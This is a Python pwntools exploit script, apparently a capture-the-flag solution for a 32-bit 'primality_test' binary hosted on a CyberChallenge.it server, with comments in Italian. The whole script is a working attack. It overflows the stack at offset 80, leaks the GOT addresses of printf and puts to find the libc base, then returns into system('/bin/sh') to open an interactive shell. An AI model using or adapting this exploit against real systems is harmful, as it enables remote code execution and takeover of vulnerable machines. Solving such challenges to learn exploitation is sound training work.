#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template primality_test
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'primality_test')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak *0x{exe.entry:x}
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)

offset = 80

main = 0x8048877

popeax_int80 = 0x08048606
popebx =0x08048435


binsh = 0xf7f30140

puts_PLT = exe.plt['puts']
puts_GOT = exe.got['puts']

printf_PLT = exe.plt['printf']
printf_GOT = exe.got['printf']


# Provo a vedere se riesco a tornare al main

# Funziona
# payload = flat(
#     b'A'*64,
#     b'A'*16,
#     main
# )

# Funziona
# payload = flat(
#     b'A'*offset,
#     main
# )

payload_puts = flat(
    b"A" * offset,
    p32(printf_PLT),
    p32(main),
    p32(puts_GOT)
)

payload_printf = flat(
    b"A" * offset,
    p32(printf_PLT),
    p32(main),
    p32(printf_GOT)
)


# io = start()
io = remote("rop.challs.cyberchallenge.it", 9130)

print(io.recvuntil(b"Enter a number: "))

print(io.sendline(payload_puts))

print(io.recvuntil(b"Please enter a number!\n"))

leak_puts_raw = io.recv(4)

puts_leak = u32(leak_puts_raw)

print("puts leak: " + hex(puts_leak))

# ===========================================

print(io.recvuntil(b"Enter a number: "))

print(io.sendline(payload_printf))

print(io.recvuntil(b"Please enter a number!\n"))

leak_printf_raw = io.recv(4)

printf_leak = u32(leak_printf_raw)

print("printf leak: " + hex(printf_leak))

printf_offset = 0x050b60
libc_base = printf_leak - printf_offset

print("libc base: " + hex(libc_base))


binsh_offset = 0x17b8cf
binsh = libc_base + binsh_offset

print("binsh leak: " + hex(binsh))

system_offset = 0x03cd10
system_leak = libc_base + system_offset

print("system: " + hex(system_leak))



# payload = flat(
#     b"A"*offset,
#     popebx, binsh,
#     popeax, 0x0b,
# )

payload = flat(
    b"A" * offset,
    system_leak,
    0x0,
    binsh
)

print(io.recvuntil(b"Enter a number: "))

io.sendline(payload)

io.interactive()

